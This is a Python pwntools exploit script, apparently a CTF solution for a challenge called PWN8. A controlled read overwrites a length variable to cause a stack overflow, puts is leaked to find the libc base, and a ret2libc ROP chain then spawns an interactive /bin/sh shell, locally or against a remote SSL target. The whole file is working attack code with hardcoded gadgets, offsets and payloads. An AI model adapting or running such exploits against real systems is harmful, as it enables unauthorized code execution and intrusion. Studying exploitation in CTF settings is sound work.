#!/usr/bin/env python3
# PWN8 exploit — controllable-size read overflow -> ret2libc (system("/bin/sh"))
#
# Vuln: sub_4006A9
#   char buf[88]  @ rbp-0x60 ; char buf_1[80] @ rbp-0xB0 ; size_t nbytes @ rbp-0x8
#   read(0, buf, 0x60)          # 96 bytes -> overwrites nbytes (bytes 88..95)
#   read(0, buf_1, nbytes)      # nbytes now attacker-controlled -> stack overflow
#
# Offsets (no PIE, base 0x400000):
#   buf_1 -> return addr = 0xB0 + 8 = 0xB8 (184)
#   first read  -> nbytes overwrite at offset 88
#
# Gadgets: pop rdi;ret @ 0x400793 , ret @ 0x400509 , pop rsi;pop r15;ret @ 0x400791
# PLT/GOT: puts@plt 0x400520 , puts@got 0x601018 , read@plt 0x400540
from pwn import *

context(arch='amd64', os='linux', log_level='info')

# ---- remote target (ctf2 / wetolink goes over ssl) ----
HOST = "127.0.0.1"
PORT = 9997
LOCAL = True   # set False to hit the remote target

# ---- fixed binary addresses ----
pop_rdi  = 0x400793
ret      = 0x400509
main     = 0x40070b
puts_plt = 0x400520
puts_got = 0x601018

# ---- libc offsets (remote = glibc 2.23 libc6_2.23-0ubuntu11.3_amd64) ----
# NOTE: local Kali is glibc 2.43 — these constants are for REMOTE ONLY.
REMOTE_PUTS   = 0x6f6a0
REMOTE_SYSTEM = 0x453a0
REMOTE_BINSH  = 0x18ce57


def exploit(io, puts_off, system_off, binsh_off):
    def overflow(chain):
        # read #1: overwrite nbytes at rbp-0x8 (offset 88..95 of the 96-byte read)
        io.recvuntil(b'input No.1:\n')
        io.send(b'A' * 88 + p64(0x200))
        # read #2: overflow buf_1 -> saved rbp -> return address
        io.recvuntil(b'input No.2:\n')
        io.send(b'A' * 184 + chain)

    # --- leak puts -> compute libc base ---
    overflow(p64(pop_rdi) + p64(puts_got) + p64(puts_plt) + p64(main))
    leak = u64(io.recv(6).ljust(8, b'\x00'))
    log.info('puts leak = %#x', leak)

    libc_base = leak - puts_off
    log.info('libc base = %#x', libc_base)
    system = libc_base + system_off
    binsh  = libc_base + binsh_off
    log.info('system = %#x, /bin/sh = %#x', system, binsh)

    # --- ret2libc: system("/bin/sh")  (extra ret keeps stack 16-byte aligned) ---
    overflow(p64(ret) + p64(pop_rdi) + p64(binsh) + p64(system))
    io.interactive()


if __name__ == '__main__':
    if LOCAL:
        libc_elf  = ELF('/lib/x86_64-linux-gnu/libc.so.6')
        puts_off  = libc_elf.sym['puts']
        system_off = libc_elf.sym['system']
        binsh_off = next(libc_elf.search(b'/bin/sh'))
        io = process('./pwn')
    else:
        puts_off   = REMOTE_PUTS
        system_off = REMOTE_SYSTEM
        binsh_off  = REMOTE_BINSH
        io = remote(HOST, PORT, ssl=True, sni=HOST)

    exploit(io, puts_off, system_off, binsh_off)
